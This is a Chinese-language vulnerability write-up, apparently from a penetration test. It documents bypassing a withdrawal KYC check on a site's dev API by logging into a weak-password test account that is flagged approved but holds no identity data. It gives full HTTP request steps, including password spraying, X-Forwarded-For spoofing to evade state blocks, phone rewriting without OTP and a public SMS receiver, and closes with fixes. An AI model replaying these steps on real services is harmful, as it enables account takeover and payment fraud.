# api-dev 提现 KYC 闸门 3192 被弱口令 KYC-approved 测试账号绕过

## 一句话
提现接口的 KYC 前置只判断 `GET /api/v1/user` 的 `userDetails.veriffStatus == "approved"`，
不校验证件数据是否存在；dev 环境遗留一个弱口令 Veriff 集成测试号（`userId=162`），
其 `veriffStatus` 早已是 `approved` 而 `identity` 为 `null`。登录它 + 补手机验证后，
提现不再返回 3192，直接推进到 VIP 最低额闸。

## 影响面 / 适用模式
适用于「提现/代付接口有 KYC 闸，但闸门实现 = 读用户表一个布尔/枚举字段」且
「环境里存在预置的 KYC 已过审测试账号（弱口令可达）」的站点。此类闸门等于可登录即过。

## 前置条件
1. dev/staging 直连（本目标 dev 无 Cloudflare；生产侧另有 CF 口径）。
2. 请求头：浏览器 UA + 站点 `Origin`/`Referer` + 干净美国住宅 IP 的 `X-Forwarded-For`
   （例 `X-Forwarded-For: 72.229.28.185`；登录/注册侧按 XFF 做州级封锁）。
3. 一个可从公共接码平台读取短信的号码（示例 `+1 2543207589`，无需实名）。
4. 测试号弱口令（按常见测试号候选字典喷洒；登录接口本身无失败锁定，见同族账号枚举条目）。
   正文中口令以 `<REDACTED>` 表示。

## 复现步骤（五步）

### ① 弱口令登录测试号
```http
POST /api/v1/user/login
Content-Type: application/json

{"username":"veriff","password":"<REDACTED>"}
```
```json
200 {"data":{"userId":162,"accessToken":"<REDACTED>"},"errors":[]}
```

### ② 确认 KYC 字段已 approved 且无证件数据（核心判据）
```http
GET /api/v1/user
Authorization: Bearer <token>
```
```json
200 userDetails = {
  "veriffStatus": "approved",
  "identity": null,          // 无任何证件/KYC 数据
  "stateCode": "AZ", "city": "...", "postalCode": "55555"
}
// 同时 userWallet: GC 1000.00 / PSC 5.00 / RSC 0.00
// currentVipTier.minWithdrawalLimit = 10
```
`veriffStatus=approved` + `identity=null` 即为「标志位过审、无实质 KYC」。

### ③ 手机号无 OTP 直接改写
```http
PUT /api/v1/user/update-user
Authorization: Bearer <token>

{"phone":"2543207589"}
```
→ `200 {"data":{"success":true}}`

### ④ OTP 下发到攻击者可控号码
```http
POST /api/v1/user/send-mobile-otp
{"phone":"2543207589","phoneCode":"+1","userId":162}
```
→ `200 {"data":{"message":"OTP sent successfully"}}`；接码页面收到短信
（正文示例：`724036 is your one time password (OTP) for user authentication ...`）。

### ⑤ 校验 OTP，满足手机验证前置
```http
POST /api/v1/user/verify-mobile-otp
{"phone":"2543207589","userId":162,"otp":"<接码读到的 6 位>"}
```
→ `200 {"success":true,"message":"Mobile number verified successfully"}`

### ⑥ 对照 + 验证 KYC 闸被绕过
```http
POST /api/v1/payment/fyntek/withdraw
Authorization: Bearer <token>
Content-Type: application/json

{"amount":-22,"paymentMethod":"SKRILL"}
```
| 账号 | userDetails.veriffStatus | 手机已验证 | 响应 |
|---|---|---|---|
| 362（对照） | `null` | 是 | `400 {"error":"KYCVerificationRequired","code":3192}` |
| 162（测试号） | `approved` | 是 | `400 {"error":"RedemptionAmountBelowVipMinimum","code":3198}` |
| 162，正金额 22 | `approved` | 是 | `400 {"error":"InsufficientRedeemableFunds","code":3071}` |

结论：唯一变量是 `veriffStatus`，3192 消失 → KYC 前置退化为可登录测试号的标志位。
金额闸门（3198 VIP 最低额、3071 可赎回余额）仍然生效，是绕过 KYC 后的下一道墙。

## 判据速查
- `veriffStatus == "approved"` 且 `identity == null` → 高位疑点（假过审）。
- 同请求在 `veriffStatus=null` 的账号返回 3192、在 `approved` 账号不返回 3192 → 唯一判据成立。
- 提现前后 `GET /user`、`GET /user/transactions` 逐字节一致（钱包 0/1000/5/0，流水仅
  `welcomed_bonus`）→ 未生成提现单，无资金变动。

## 失败/常见原因
- 不带 XFF 或 XFF 落在被封锁州 → `403 Country/State Blocked`；dev 无 XFF 直接 403(3156)。
- 不带浏览器 UA / 错误 Origin → 被前置网关拦。
- 手机验证未完成 → 提现先撞 `3191 PhoneVerificationRequired`（见同族 OTP 条目），
  与 3192 是两个独立闸，顺序上先 3191 后 3192。
- 走平台代理而非 `--noproxy '*'` 会落到不同边缘节点，dev 侧未必复现。
- 真实 Veriff SaaS 侧：自建号 `GET /user/init-veriff-kyc` 拿到的 JWT 打开是真实
  `saas.veriff.com`（cid=saas-3），无 sandbox 自批通道，伪造回调路径均 catch-all，
  即「想自己造一个 approved 号」不可行 —— 只能捡现成的已过审测试号。

## 修复建议
- KYC 闸门改为校验审核实体（`identity != null` / Veriff decision 记录 / 审核流水），
  而不是用户表上的展示字段。
- 清理 dev/staging 的集成测试账号：强制重置口令、禁用或加环境白名单，禁止其在
  提现链路上被当作真实用户。
- 提现接口的闸门判定与钱包/风控在同一次事务内复核，避免只读缓存字段。
